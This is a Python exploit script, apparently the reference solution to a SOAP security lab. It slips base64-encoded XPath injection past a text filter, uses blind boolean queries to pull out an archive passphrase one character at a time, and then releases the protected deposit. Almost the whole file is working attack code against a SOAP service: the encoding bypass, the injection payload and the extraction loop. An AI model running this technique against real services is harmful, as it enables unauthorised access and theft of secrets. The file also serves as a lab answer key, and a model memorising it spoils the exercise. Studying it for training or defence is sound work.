#!/usr/bin/env python3
"""SOAP-VH-01 reference solution: Records Centre retention check, one bit through SOAP encodings.

1. The RecordsArchive WSDL (/soap/RecordsArchive?wsdl) describes CheckRetention(reference), RPC/encoded, which
   answers only <retained>true|false</retained>, and ReleaseArchive(archive, passphrase).
2. A quote, a character reference, a CDATA section or the words or/and/contains in the message are refused by a
   screen on the raw text. A part typed xsi:type="xsd:base64Binary" (SOAP encoding) is decoded after the screen,
   and the decoded reference (at most 48 characters) lands in [@reference='…' and @status='retained'].
3. x'or <condition> and'a turns the answer into one bit; the deposit's passphrase is read one character at a time
   with substring(//passphrase,i,1).
4. ReleaseArchive(ARC-2026-0118, passphrase) releases the deposit.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import base64
import html
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "SOAP-VH-01"
USERNAME = "jordan.reyes"
SERVICE = "/soap/RecordsArchive"
NS = "urn:nexacorp:records-centre:2012"
DEPOSIT = "ARC-2026-0118"
MAX_REFERENCE = 48
# The issued passphrases use lower-case letters and digits; the rest only in case they ever differ.
ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789lo01ABCDEFGHIJKLMNOPQRSTUVWXYZ-_."


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.actions = {}
        self.calls = 0

    def http(self, method, path, body=None, headers=None):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def soap(self, operation, parts):
        """An RPC/encoded call. parts: [(name, text, xsi type)]; text is written as XML text."""
        accessors = "".join(f'<{name} xsi:type="{kind}">{html.escape(text, quote=False)}</{name}>'
                            for name, text, kind in parts)
        envelope = ('<?xml version="1.0" encoding="utf-8"?>'
                    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                    f'xmlns:arc="{NS}" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
                    'xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
                    f"<soap:Body><arc:{operation}>{accessors}</arc:{operation}></soap:Body></soap:Envelope>")
        self.calls += 1
        return self.http("POST", SERVICE, envelope, {"Content-Type": "text/xml; charset=utf-8",
                                                     "SOAPAction": f'"{self.actions[operation]}"',
                                                     "Authorization": f"Bearer {self.token}"})


def fault(text):
    m = re.search(r"<faultstring>([^<]*)</faultstring>", text)
    return html.unescape(m.group(1)) if m else None


def element(text, name):
    m = re.search(rf"<(?:\w+:)?{name}(?:\s[^>]*)?>([^<]*)</(?:\w+:)?{name}>", text)
    return html.unescape(m.group(1)) if m else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1: the service description. RPC/encoded, so each part may carry its own xsi:type.
    status, wsdl = c.http("GET", SERVICE + "?wsdl")
    c.actions = dict((name, action) for action, name in re.findall(r'soapAction="([^"]*#(\w+))"', wsdl))
    example = re.search(r"for example (RC-\d{4}-\d{4})", wsdl)
    if status != 200 or "CheckRetention" not in c.actions or "ReleaseArchive" not in c.actions or not example:
        finish(False, reason=f"the RecordsArchive WSDL is not available (HTTP {status})")
    encoded = 'use="encoded"' in wsdl
    log(f"WSDL: {sorted(c.actions)}; RPC/encoded: {encoded}; example reference {example.group(1)}")

    def check(reference, kind="xsd:string"):
        status, reply = c.soap("CheckRetention", [("reference", reference, kind)])
        return status, element(reply, "retained"), fault(reply)

    log(f"documented use: {check(example.group(1))}")
    log(f"a quote in the text: {check(example.group(1) + chr(39) + ' or 1=1')}")
    log(f"another type: {check('2026-01-01', 'xsd:date')}")

    # Step 2: the screen reads the raw text; base64Binary is decoded after it. One bit per request.
    def ask(condition):
        payload = f"x'or {condition} and'a"
        if len(payload) > MAX_REFERENCE:
            finish(False, reason=f"payload over {MAX_REFERENCE} characters: {payload}")
        status, retained, problem = check(base64.b64encode(payload.encode()).decode(), "xsd:base64Binary")
        if problem:
            finish(False, reason=f"the encoded reference is refused: {problem}")
        return retained == "true"

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the retention check does not flip on an encoded condition")
    log("an encoded quote reaches the query: the answer flips with the condition")
    if not ask("count(//passphrase)=1"):
        finish(False, reason="no passphrase node in the archive")
    length = next((n for n in range(1, 33) if ask(f"string-length(//passphrase)={n}")), None)
    if not length:
        finish(False, reason="could not read the passphrase length")
    log(f"the passphrase has {length} characters")

    # Step 3: one character at a time.
    passphrase = ""
    for i in range(1, length + 1):
        found = next((ch for ch in ALPHABET if ask(f"substring(//passphrase,{i},1)='{ch}'")), None)
        if found is None:
            finish(False, reason=f"character {i} is outside the alphabet")
        passphrase += found
        log(f"passphrase so far: {passphrase}")
    log(f"{c.calls} SOAP calls")

    # Step 4: release the deposit with it.
    status, reply = c.soap("ReleaseArchive", [("archive", DEPOSIT, "xsd:string"),
                                              ("passphrase", passphrase, "xsd:string")])
    if status != 200 or element(reply, "released") != "true":
        finish(False, reason=f"ReleaseArchive refused the passphrase (HTTP {status}: {fault(reply)})")
    finish(True, deposit=DEPOSIT, passphrase=passphrase, event="archive.unlocked")


if __name__ == "__main__":
    main()
